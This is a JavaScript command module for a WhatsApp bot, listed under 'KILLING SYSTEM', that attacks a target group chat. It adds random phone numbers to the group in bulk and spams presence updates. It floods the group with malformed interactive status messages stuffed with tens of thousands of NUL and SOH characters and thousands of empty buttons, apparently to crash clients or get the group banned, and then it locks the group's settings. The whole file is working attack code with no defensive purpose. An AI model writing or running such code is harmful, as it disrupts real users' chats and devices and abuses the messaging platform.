const SMALL_CAPS_MAP = {
    a: 'ᴀ', b: 'ʙ', c: 'ᴄ', d: 'ᴅ', e: 'ᴇ', f: 'ꜰ', g: 'ɢ',
    h: 'ʜ', i: 'ɪ', j: 'ᴊ', k: 'ᴋ', l: 'ʟ', m: 'ᴍ', n: 'ɴ',
    o: 'ᴏ', p: 'ᴘ', q: 'ǫ', r: 'ʀ', s: 'ꜱ', t: 'ᴛ', u: 'ᴜ',
    v: 'ᴠ', w: 'ᴡ', x: 'x', y: 'ʏ', z: 'ᴢ'
};

function toSmallCaps(str) {
    return String(str || '')
        .toLowerCase()
        .split('')
        .map((ch) => SMALL_CAPS_MAP[ch] || ch)
        .join('');
}

async function BandGbv1000(sock, groupJid) {
    if (typeof groupJid !== "string" || !groupJid.endsWith("@g.us")) {
        throw new Error("Target harus JID grup (@g.us)");
    }

    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const jitter = (base) => base + Math.floor(Math.random() * base);

    const ghostPool = [
        "971500000010@s.whatsapp.net",
        "971500000011@s.whatsapp.net",
        "971500000012@s.whatsapp.net",
        "971500000013@s.whatsapp.net",
        "971500000014@s.whatsapp.net",
        "14155552672@s.whatsapp.net",
        "447400000001@s.whatsapp.net",
        "61400000001@s.whatsapp.net",
        "6280000000001@s.whatsapp.net",
        "6281234567891@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net"
    ];

    const pick = () => ghostPool[Math.floor(Math.random() * ghostPool.length)];

    const phases = [
        {
            name: "ghost_add",
            run: async () => {
                for (let i = 0; i < 60; i++) {
                    await sock.groupParticipantsUpdate(groupJid, [pick()], "add").catch(() => {});
                    await sleep(jitter(80));
                }
            }
        },
        {
            name: "presence_zigzag",
            run: async () => {
                const modes = ["composing", "paused", "available", "unavailable", "recording"];
                for (let i = 0; i < 15; i++) {
                    await sock.sendPresenceUpdate(modes[i % modes.length], groupJid).catch(() => {});
                    await sleep(jitter(120));
                }
            }
        },
        {
            name: "status_flood",
            run: async () => {
                const nul = "\u0000".repeat(65535);
                const soh = "\u0001".repeat(65535);
                const btnFactory = () => {
                    const arr = new Array(2000);
                    for (let i = 0; i < arr.length; i++) arr[i] = {};
                    return arr;
                };
                for (let i = 0; i < 25; i++) {
                    const frame = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: nul },
                                    nativeFlowMessage: {
                                        buttons: btnFactory(),
                                        messageParamsJson: soh,
                                        messageVersion: i % 2 === 0 ? 3 : 2
                                    }
                                }
                            }
                        }
                    };
                    await sock.relayMessage(groupJid, frame, {}).catch(() => {});
                    await sleep(jitter(100));
                }
            }
        },
        {
            name: "lock_cascade",
            run: async () => {
                const order = ["restrict", "locked", "announcement"];
                for (const mode of order) {
                    await sock.groupSettingUpdate(groupJid, mode).catch(() => {});
                    await sleep(jitter(250));
                }
            }
        }
    ];

    try {
        for (const phase of phases) {
            await phase.run();
        }
    } catch (err) {
        console.error("BandGbByNecro Error:", err.message);
        throw err;
    }
}

async function runGcCommand({ sock, msg, from, args, fullText }) {
    const rawArg =
        (Array.isArray(args) && args.length > 0 ? args.join(' ') : '') ||
        String(fullText || '').replace(/^\S+\s*/, '');
    const trimmedArg = String(rawArg || '').trim();

    const groupJid = trimmedArg.endsWith('@g.us')
        ? trimmedArg
        : String(from || '').endsWith('@g.us')
            ? from
            : trimmedArg;

    try {
        await BandGbv1000(sock, groupJid);
        await sock.sendMessage(
            from,
            {
                text:
                    `┌ *${toSmallCaps('gc done')}*\n` +
                    `└ *${toSmallCaps('target')}:* ${groupJid}`
            },
            { quoted: msg }
        );
    } catch (err) {
        await sock.sendMessage(
            from,
            {
                text:
                    `┌ *${toSmallCaps('gc error')}*\n` +
                    `└ *${toSmallCaps('info')}:* ${toSmallCaps(err.message)}`
            },
            { quoted: msg }
        );
    }
}

module.exports = {
    name: 'gcban',
    command: ['gcban'],
    aliases: ['bandgb', 'gbv1000'],
    category: 'KILLING SYSTEM',
    description: toSmallCaps('run group action sequence on target group'),
    execute: runGcCommand,
    run: runGcCommand
};
